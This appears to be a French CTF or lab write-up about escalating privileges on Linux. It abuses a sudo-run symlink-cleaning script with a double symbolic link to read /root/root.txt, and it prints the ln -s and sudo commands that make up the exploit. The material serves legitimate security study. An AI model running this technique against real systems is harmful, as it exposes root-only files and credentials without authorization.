---
icon: terminal
---

# Sudo (double lien symbolique) - Élévation de privilèges Linux

### SUDO - Clean\_synLink.sh

Nous recherchons une vulnérabilité permettant une élévation de privilèges. Nous découvrons un fichier avec des permissions SUID.

<figure><img src="../../.gitbook/assets/image (2615).png" alt=""><figcaption></figcaption></figure>

#### **Analyse du Script de Nettoyage de Symlink**

> Nous analysons un script nommé `clean_symlink.sh`, qui vérifie si le fichier fourni en argument est un symlink pointant vers un fichier `.png`. Si le symlink pointe vers un fichier critique, le script le supprime. Sinon, il déplace le symlink dans le répertoire `/var/quarantined/`. Si la variable d'environnement `CHECK_CONTENT` est définie sur `true`, le script tente de lire le contenu du fichier.

Voici la commande pour créer les symlinks nécessaires à l'exploitation :

```bash
ln -s /root/root.txt flag.txt
ln -s /home/bob/flag.txt flag.png
```

Ensuite, nous exécutons le script avec la commande suivante pour obtenir le flag root :

```bash
sudo CHECK_CONTENT=true /usr/bin/bash /opt/ghost/clean_symlink.sh /home/bob/flag.png 
```

Nous obtenons ainsi le flag `root.txt`.

<figure><img src="../../.gitbook/assets/image (2616).png" alt=""><figcaption></figcaption></figure>
